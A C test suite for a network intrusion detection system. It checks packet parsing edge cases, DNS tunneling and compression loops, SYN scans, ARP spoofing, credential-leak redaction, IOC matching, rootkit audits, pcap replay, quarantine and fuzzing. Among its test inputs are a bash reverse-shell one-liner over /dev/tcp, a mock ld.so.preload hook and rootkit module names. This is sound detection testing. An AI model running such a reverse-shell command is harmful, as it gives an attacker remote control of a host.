/* SPDX-License-Identifier: GPL-2.0-or-later */
#include "kaal_ids.h"
#include "kaal_quarantine.h"
#include "kaal_rules.h"
#include "kaalclam.h"
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static unsigned checks, failures;

#define CHECK(cond)                                                                                \
    do {                                                                                           \
        ++checks;                                                                                  \
        if (!(cond)) {                                                                             \
            ++failures;                                                                            \
            fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond);                        \
        }                                                                                          \
    } while (0)

static void put_be16(uint8_t *p, uint16_t v) {
    p[0] = (uint8_t)(v >> 8);
    p[1] = (uint8_t)(v & 0xFF);
}

static void put_le32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v & 0xFF);
    p[1] = (uint8_t)((v >> 8) & 0xFF);
    p[2] = (uint8_t)((v >> 16) & 0xFF);
    p[3] = (uint8_t)((v >> 24) & 0xFF);
}

static size_t build_eth_ipv4_tcp(uint8_t *out, uint8_t s4, uint16_t sport, uint16_t dport,
                                 uint8_t flags, const char *payload) {
    size_t plen = payload ? strlen(payload) : 0;
    memset(out, 0, 54 + plen);
    put_be16(out + 12, 0x0800);
    out[14] = 0x45;
    put_be16(out + 16, (uint16_t)(40 + plen));
    out[23] = 6; /* TCP */
    out[26] = 192; out[27] = 168; out[28] = 1; out[29] = s4;
    out[30] = 203; out[31] = 0; out[32] = 113; out[33] = 5;
    put_be16(out + 34, sport);
    put_be16(out + 36, dport);
    out[46] = 0x50; /* doff=5 */
    out[47] = flags;
    if (plen)
        memcpy(out + 54, payload, plen);
    return 54 + plen;
}

static size_t build_eth_ipv4_udp_dns(uint8_t *out, const char *qname_wire, size_t qlen) {
    size_t dns_len = 12 + qlen + 4;
    memset(out, 0, 42 + dns_len);
    put_be16(out + 12, 0x0800);
    out[14] = 0x45;
    put_be16(out + 16, (uint16_t)(28 + dns_len));
    out[23] = 17; /* UDP */
    out[26] = 10; out[27] = 0; out[28] = 0; out[29] = 42;
    out[30] = 8; out[31] = 8; out[32] = 8; out[33] = 8;
    put_be16(out + 34, 53000);
    put_be16(out + 36, 53);
    put_be16(out + 38, (uint16_t)(8 + dns_len));
    put_be16(out + 46, 1); /* qdcount=1 */
    memcpy(out + 54, qname_wire, qlen);
    return 42 + dns_len;
}

static size_t build_eth_arp(uint8_t *out, uint8_t ip_last, uint8_t mac_last) {
    memset(out, 0, 42);
    put_be16(out + 12, 0x0806);
    put_be16(out + 14, 1);
    put_be16(out + 16, 0x0800);
    out[18] = 6; out[19] = 4;
    put_be16(out + 20, 2); /* reply */
    out[22] = 0xaa; out[27] = mac_last;
    out[28] = 192; out[29] = 168; out[30] = 1; out[31] = ip_last;
    return 42;
}

static size_t build_eth_ipv4_tls_sni(uint8_t *out, const char *sni) {
    size_t slen = strlen(sni);
    size_t sni_ext_len = 2 + 1 + 2 + slen;
    size_t ext_len = 4 + sni_ext_len;
    size_t hs_body = 2 + 32 + 1 + 2 + 2 + 1 + 1 + 2 + ext_len;
    size_t rec_len = 4 + hs_body;
    uint8_t tls[512];
    memset(tls, 0, sizeof(tls));
    size_t o = 0;
    tls[o++] = 0x16; tls[o++] = 0x03; tls[o++] = 0x01;
    put_be16(tls + o, (uint16_t)rec_len); o += 2;
    tls[o++] = 0x01; tls[o++] = 0x00;
    put_be16(tls + o, (uint16_t)hs_body); o += 2;
    tls[o++] = 0x03; tls[o++] = 0x03;
    o += 32; /* random */
    tls[o++] = 0; /* sid_len */
    put_be16(tls + o, 2); o += 2; /* cipher len */
    o += 2;
    tls[o++] = 1; /* comp len */
    o += 1;
    put_be16(tls + o, (uint16_t)ext_len); o += 2;
    put_be16(tls + o, 0x0000); o += 2; /* server_name */
    put_be16(tls + o, (uint16_t)sni_ext_len); o += 2;
    put_be16(tls + o, (uint16_t)(1 + 2 + slen)); o += 2;
    tls[o++] = 0x00; /* host_name */
    put_be16(tls + o, (uint16_t)slen); o += 2;
    memcpy(tls + o, sni, slen); o += slen;

    memset(out, 0, 54 + o);
    put_be16(out + 12, 0x0800);
    out[14] = 0x45;
    put_be16(out + 16, (uint16_t)(40 + o));
    out[23] = 6;
    out[26] = 10; out[27] = 0; out[28] = 0; out[29] = 9;
    out[30] = 198; out[31] = 51; out[32] = 100; out[33] = 9;
    put_be16(out + 34, 44444);
    put_be16(out + 36, 443);
    out[46] = 0x50;
    out[47] = 0x18;
    memcpy(out + 54, tls, o);
    return 54 + o;
}

static void test_truncation_and_header_boundaries(kaal_ids_ctx_t *ids) {
    /* Exhaustive truncation lengths 0..64 */
    uint8_t base[128];
    size_t blen = build_eth_ipv4_tcp(base, 10, 1234, 80, 0x02, "GET / HTTP/1.1\r\n\r\n");
    kaal_ids_frame_info_t info;
    for (size_t L = 0; L < 54; ++L) {
        CHECK(!kaal_ids_parse_frame(base, L, &info));
        CHECK(kaal_ids_inspect_packet(ids, base, L, 1000, NULL) == KAAL_IDS_MALFORMED_FRAME);
    }
    CHECK(kaal_ids_parse_frame(base, blen, &info) && info.valid && info.dst_port == 80);

    /* Malformed IPv4 IHL values: 0, 1, 4, 15 */
    for (uint8_t ihl = 0; ihl <= 15; ++ihl) {
        uint8_t f[80];
        memcpy(f, base, 60);
        f[14] = (uint8_t)(0x40 | ihl);
        bool ok = kaal_ids_parse_frame(f, 60, &info);
        if (ihl < 5)
            CHECK(!ok);
        else if (14 + (size_t)ihl * 4 > 60)
            CHECK(!ok);
    }

    /* Malformed TCP doff values: 0, 4, 15 */
    for (uint8_t doff = 0; doff <= 15; ++doff) {
        uint8_t f[80];
        memcpy(f, base, 60);
        f[46] = (uint8_t)(doff << 4);
        bool ok = kaal_ids_parse_frame(f, 60, &info);
        if (doff < 5 || 34 + (size_t)doff * 4 > 58)
            CHECK(!ok);
    }

    /* Single & double 802.1Q VLAN tags */
    uint8_t vlan[128];
    memset(vlan, 0, sizeof(vlan));
    put_be16(vlan + 12, 0x8100);
    put_be16(vlan + 16, 0x8100);
    put_be16(vlan + 20, 0x0800);
    vlan[22] = 0x45;
    put_be16(vlan + 24, 40);
    vlan[31] = 6;
    vlan[54] = 0x50;
    CHECK(kaal_ids_parse_frame(vlan, 62, &info) && info.ip_version == 4 && info.proto == 6);
    CHECK(!kaal_ids_parse_frame(vlan, 16, &info));
}

static void test_dns_loops_and_tunneling(kaal_ids_ctx_t *ids) {
    uint8_t f[512];
    /* Self-referencing DNS compression pointer loop (0xC0 0x0C at offset 12) */
    const uint8_t loop1[] = {0xC0, 0x0C};
    size_t n = build_eth_ipv4_udp_dns(f, (const char *)loop1, sizeof(loop1));
    kaal_ids_frame_info_t info;
    CHECK(kaal_ids_parse_frame(f, n, &info) && info.dns_qname[0] == '\0');

    /* Out-of-bounds compression pointer */
    const uint8_t oob[] = {0xC0, 0xFF};
    n = build_eth_ipv4_udp_dns(f, (const char *)oob, sizeof(oob));
    CHECK(kaal_ids_parse_frame(f, n, &info) && info.dns_qname[0] == '\0');

    /* Two-node cycle */
    const uint8_t cyc[] = {0xC0, 0x0E, 0xC0, 0x0C};
    n = build_eth_ipv4_udp_dns(f, (const char *)cyc, sizeof(cyc));
    CHECK(kaal_ids_parse_frame(f, n, &info) && info.dns_qname[0] == '\0');

    /* High-entropy 52-char DNS tunneling label -> ALERT */
    uint8_t tun[80];
    const char *lbl = "a8F3k9Z2pQ7mX1vR4wN6cB0tY5hJ8sL2dG9qK3eW7uI1oP4xV6zM";
    tun[0] = (uint8_t)strlen(lbl);
    memcpy(tun + 1, lbl, strlen(lbl));
    tun[1 + strlen(lbl)] = 3;
    memcpy(tun + 2 + strlen(lbl), "com", 3);
    tun[5 + strlen(lbl)] = 0;
    n = build_eth_ipv4_udp_dns(f, (const char *)tun, 6 + strlen(lbl));
    kaal_ids_finding_t fd;
    CHECK(kaal_ids_inspect_packet(ids, f, n, 2000, &fd) == KAAL_IDS_DNS_TUNNEL && fd.is_alert);

    /* Normal benign DNS query -> NONE */
    const uint8_t okdns[] = {7, 'e', 'x', 'a', 'm', 'p', 'l', 'e', 3, 'c', 'o', 'm', 0};
    n = build_eth_ipv4_udp_dns(f, (const char *)okdns, sizeof(okdns));
    CHECK(kaal_ids_inspect_packet(ids, f, n, 2000, &fd) == KAAL_IDS_NONE);
}

static void test_syn_scan_arp_cred_shell_and_iocs(kaal_ids_ctx_t *ids) {
    uint8_t f[1024];
    kaal_ids_finding_t fd;

    /* 11 unique ports -> NO alert; 12th unique port -> SYN_SCAN alert */
    for (uint16_t p = 1; p <= 11; ++p) {
        size_t n = build_eth_ipv4_tcp(f, 50, 40000, p, 0x02, NULL);
        CHECK(kaal_ids_inspect_packet(ids, f, n, 5000 + p, &fd) == KAAL_IDS_NONE);
    }
    /* Duplicate retry on port 5 must NOT trigger */
    size_t nd = build_eth_ipv4_tcp(f, 50, 40000, 5, 0x02, NULL);
    CHECK(kaal_ids_inspect_packet(ids, f, nd, 5020, &fd) == KAAL_IDS_NONE);
    /* ACK packets must NOT trigger */
    size_t na = build_eth_ipv4_tcp(f, 50, 40000, 99, 0x12, NULL);
    CHECK(kaal_ids_inspect_packet(ids, f, na, 5021, &fd) == KAAL_IDS_NONE);
    /* 12th unique SYN port -> ALERT */
    size_t n12 = build_eth_ipv4_tcp(f, 50, 40000, 12, 0x02, NULL);
    CHECK(kaal_ids_inspect_packet(ids, f, n12, 5022, &fd) == KAAL_IDS_SYN_SCAN && fd.is_alert);

    /* Saturate scan slots (> 256 src IPs) safely */
    for (int i = 0; i < 270; ++i) {
        size_t ns = build_eth_ipv4_tcp(f, (uint8_t)(i & 0xFF), 50000, (uint16_t)(100 + i), 0x02, NULL);
        (void)kaal_ids_inspect_packet(ids, f, ns, 9000 + (uint64_t)i, &fd);
    }

    /* ARP spoofing: same IP, same MAC ok; flipped MAC -> ALERT */
    size_t a1 = build_eth_arp(f, 1, 0x11);
    CHECK(kaal_ids_inspect_packet(ids, f, a1, 10000, &fd) == KAAL_IDS_NONE);
    CHECK(kaal_ids_inspect_packet(ids, f, a1, 10500, &fd) == KAAL_IDS_NONE);
    size_t a2 = build_eth_arp(f, 1, 0xEE);
    CHECK(kaal_ids_inspect_packet(ids, f, a2, 11000, &fd) == KAAL_IDS_ARP_SPOOF && fd.is_alert);

    /* Cleartext credential leak (secret MUST be redacted!) */
    const char *leak = "GET / HTTP/1.1\r\nAuthorization: Basic dXNlcjpzZWNyZXQ=\r\n\r\n";
    size_t nl = build_eth_ipv4_tcp(f, 70, 51234, 80, 0x18, leak);
    CHECK(kaal_ids_inspect_packet(ids, f, nl, 12000, &fd) == KAAL_IDS_CRED_LEAK && fd.is_alert);
    CHECK(strstr(fd.detail, "dXNlcjpzZWNyZXQ=") == NULL);

    /* Reverse shell payload */
    size_t nsh = build_eth_ipv4_tcp(f, 71, 51235, 4444, 0x18, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
    CHECK(kaal_ids_inspect_packet(ids, f, nsh, 12100, &fd) == KAAL_IDS_SHELL_PAYLOAD && fd.is_alert);

    /* TLS ClientHello SNI matching Pegasus-style test IOC domain */
    size_t nsni = build_eth_ipv4_tls_sni(f, "pegasus-test.invalid");
    CHECK(kaal_ids_inspect_packet(ids, f, nsni, 12200, &fd) == KAAL_IDS_IOC_MATCH && fd.is_alert);
    size_t nsni_ok = build_eth_ipv4_tls_sni(f, "example.org");
    CHECK(kaal_ids_inspect_packet(ids, f, nsni_ok, 12300, &fd) == KAAL_IDS_NONE);
}

static void test_rootkit_pcap_quarantine_and_fuzz(kaal_ids_ctx_t *ids) {
    char tmpl[] = "/tmp/kaal-ids-test-XXXXXX";
    char *dir = mkdtemp(tmpl);
    CHECK(dir != NULL);
    if (!dir)
        return;

    /* Rootkit module name check */
    CHECK(kaal_ids_is_known_rootkit_module("diamorphine"));
    CHECK(kaal_ids_is_known_rootkit_module("Reptile"));
    CHECK(!kaal_ids_is_known_rootkit_module("iwlwifi"));

    /* Mock /etc/ld.so.preload */
    char preload[PATH_MAX];
    CHECK(kc_path(preload, dir, "ld.so.preload"));
    FILE *fp = fopen(preload, "wb");
    CHECK(fp != NULL);
    if (fp) {
        fputs("/tmp/evil_hook.so\n", fp);
        fclose(fp);
    }
    CHECK(kaal_ids_audit_rootkit_and_spyware(ids, preload) >= 1);

    /* Offline PCAP replay (valid + corrupt magic + truncated) */
    char pcap[PATH_MAX], bad_pcap[PATH_MAX];
    CHECK(kc_path(pcap, dir, "capture.pcap"));
    CHECK(kc_path(bad_pcap, dir, "bad.pcap"));
    uint8_t pkt[512];
    size_t plen = build_eth_ipv4_tls_sni(pkt, "pegasus-test.invalid");
    FILE *pf = fopen(pcap, "wb");
    CHECK(pf != NULL);
    if (pf) {
        uint8_t ghdr[24] = {0};
        put_le32(ghdr, 0xa1b2c3d4U);
        ghdr[4] = 2; ghdr[6] = 4;
        put_le32(ghdr + 16, 65535);
        put_le32(ghdr + 20, 1); /* Ethernet */
        fwrite(ghdr, 1, 24, pf);
        uint8_t phdr[16] = {0};
        put_le32(phdr, 1700000000U);
        put_le32(phdr + 8, (uint32_t)plen);
        put_le32(phdr + 12, (uint32_t)plen);
        fwrite(phdr, 1, 16, pf);
        fwrite(pkt, 1, plen, pf);
        fclose(pf);
    }
    uint64_t pkts = 0, alerts = 0;
    char err[256] = {0};
    CHECK(kaal_ids_replay_pcap(ids, pcap, NULL, &pkts, &alerts, err, sizeof(err)));
    CHECK(pkts == 1 && alerts == 1);

    FILE *bf = fopen(bad_pcap, "wb");
    if (bf) {
        fputs("NOT_A_PCAP_FILE_HEADER_BYTES", bf);
        fclose(bf);
    }
    CHECK(!kaal_ids_replay_pcap(ids, bad_pcap, NULL, &pkts, &alerts, err, sizeof(err)));

    /* Quarantine confirmed artifact + refuse review-only + refuse OS path */
    char state[PATH_MAX], art_dir[PATH_MAX], evil_art[PATH_MAX];
    CHECK(kc_path(state, dir, "state"));
    CHECK(kc_path(art_dir, dir, "artifacts"));
    CHECK(mkdir(state, 0700) == 0);
    CHECK(mkdir(art_dir, 0700) == 0);
    CHECK(kc_path(evil_art, art_dir, "dropper.txt"));
    FILE *ef = fopen(evil_art, "wb");
    if (ef) {
        fputs("beacon=pegasus-test.invalid\n", ef);
        fclose(ef);
    }
    char qid[64] = {0};
    CHECK(!kaal_ids_quarantine_artifact(state, evil_art, "review", false, NULL, qid, sizeof(qid),
                                        err, sizeof(err)));
    CHECK(!kaal_ids_quarantine_artifact(state, "/etc/passwd", "alert", true, NULL, qid, sizeof(qid),
                                        err, sizeof(err)));
    unsigned qcnt = 0;
    CHECK(kaal_ids_audit_artifact_dir(ids, art_dir, true, state, NULL, &qcnt) == 1 && qcnt == 1);
    CHECK(access(evil_art, F_OK) != 0);

    /* Deterministic 1,024-frame PRNG fuzz sweep under ASan/UBSan */
    uint64_t seed = 0x123456789abcdef0ULL;
    uint8_t fuzz[1600];
    for (int i = 0; i < 1024; ++i) {
        seed = seed * 6364136223846793005ULL + 1442695040888963407ULL;
        size_t flen = (size_t)(seed % sizeof(fuzz));
        for (size_t j = 0; j < flen; ++j) {
            seed = seed * 6364136223846793005ULL + 1442695040888963407ULL;
            fuzz[j] = (uint8_t)(seed >> 56);
        }
        if (i % 4 == 0 && flen >= 42) {
            put_be16(fuzz + 12, 0x0800);
            fuzz[14] = 0x45;
        }
        kaal_ids_finding_t fd;
        (void)kaal_ids_inspect_packet(ids, fuzz, flen, 20000 + (uint64_t)i, &fd);
    }

    char cmd[PATH_MAX + 32];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", dir);
    if (system(cmd) != 0)
        fprintf(stderr, "warning: failed to remove %s\n", dir);
}

int main(void) {
    kaal_ioc_store_t iocs;
    kaal_ioc_init(&iocs);
    char tmpl[] = "/tmp/kaal-ids-ioc-XXXXXX";
    char *idir = mkdtemp(tmpl);
    if (idir) {
        char ipath[PATH_MAX], err[256] = {0};
        if (kc_path(ipath, idir, "iocs.ndjson")) {
            FILE *fp = fopen(ipath, "wb");
            if (fp) {
                fputs("{\"id\":\"TEST-PEG-001\",\"name\":\"Synthetic Pegasus Test IOC\","
                      "\"category\":\"spyware\",\"severity\":\"alert\",\"type\":\"domain\","
                      "\"pattern\":\"pegasus-test.invalid\"}\n",
                      fp);
                fclose(fp);
            }
            CHECK(kaal_ioc_load_ndjson(&iocs, ipath, err, sizeof(err)));
            unlink(ipath);
        }
        rmdir(idir);
    }

    kaal_ids_ctx_t *ids = kaal_ids_create(NULL, &iocs);
    CHECK(ids != NULL);
    test_truncation_and_header_boundaries(ids);
    test_dns_loops_and_tunneling(ids);
    test_syn_scan_arp_cred_shell_and_iocs(ids);
    test_rootkit_pcap_quarantine_and_fuzz(ids);
    kaal_ids_destroy(ids);
    kaal_ioc_destroy(&iocs);

    printf("ids_sniffer boundary tests: %u checks, %u failures\n", checks, failures);
    return failures ? 1 : 0;
}
